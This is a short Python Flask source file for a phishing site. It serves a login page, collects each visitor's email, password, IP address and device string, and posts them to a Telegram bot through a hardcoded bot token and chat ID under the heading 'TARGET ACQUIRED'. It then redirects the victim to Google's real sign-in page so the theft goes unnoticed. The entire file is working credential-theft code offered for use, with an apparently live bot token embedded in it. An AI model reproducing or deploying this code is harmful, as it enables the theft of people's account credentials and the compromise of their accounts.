import requests
from flask import Flask, render_template, request, redirect

app = Flask(__name__)

# O'zingning ma'lumotlaringni shu yerga yoz
BOT_TOKEN = "8396601261:AAGIzI_qDM7P_kcOyWsRby5X7p4pS8Or7R8"
CHAT_ID = "5998012395"

def send_to_telegram(email, password, ip, ua):
    message = (
        f"🎯 *TARGET ACQUIRED* 🎯\n\n"
        f"📧 *Email:* `{email}`\n"
        f"🔑 *Pass:* `{password}`\n"
        f"🌐 *IP:* `{ip}`\n"
        f"📱 *Device:* `{ua}`"
    )
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    requests.post(url, data={"chat_id": CHAT_ID, "text": message, "parse_mode": "Markdown"})

@app.route('/')
def index():
    return render_template('login.html')

@app.route('/login', methods=['POST'])
def login():
    email = request.form.get('email')
    password = request.form.get('password')
    ip = request.remote_addr
    ua = request.headers.get('User-Agent')
    
    send_to_telegram(email, password, ip, ua)
    return redirect("https://accounts.google.com/signin")

if __name__ == "__main__":
    app.run()